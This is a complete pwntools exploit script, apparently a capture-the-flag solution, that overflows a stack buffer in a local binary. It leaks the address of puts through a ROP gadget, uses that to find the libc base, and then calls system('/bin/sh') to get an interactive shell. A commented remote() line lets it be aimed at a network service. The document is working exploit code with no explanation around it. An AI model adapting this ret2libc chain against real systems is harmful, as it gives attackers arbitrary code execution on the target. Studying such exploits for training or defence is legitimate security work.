#!/usr/bin/python3
# -*- encoding: utf-8 -*-

from pwn import *

# context.log_level = "debug"
# context.terminal = ["konsole", "-e"]
context.arch = "amd64"

p= process("./a.out")
#p=remote('',)

elf = ELF("./a.out")
libc = ELF("./libc-2.31.so")

pop_rdi = 0x00000000004011F3

puts_plt = elf.plt["puts"]
puts_got = elf.got["puts"]

main_addr = elf.sym["main"]

payload = b"a" * 0x28
payload += p64(pop_rdi)
payload += p64(puts_got)
payload += p64(puts_plt)
payload += p64(main_addr)

p.sendline(payload)

puts_addr = u64(p.recvuntil(b"\x7f")[-6:].ljust(8, b"\x00"))
log.success("puts_addr: " + hex(puts_addr))
libc_base = puts_addr - libc.sym["puts"]
log.success("libc_base: " + hex(libc_base))

system_addr = libc_base + libc.sym["system"]
binsh_addr = libc_base + next(libc.search(b"/bin/sh"))

payload = b"a" * 0x28
payload += p64(pop_rdi)
payload += p64(binsh_addr)
payload += p64(system_addr)

#gdb.attach(p)
p.sendline(payload)

p.interactive()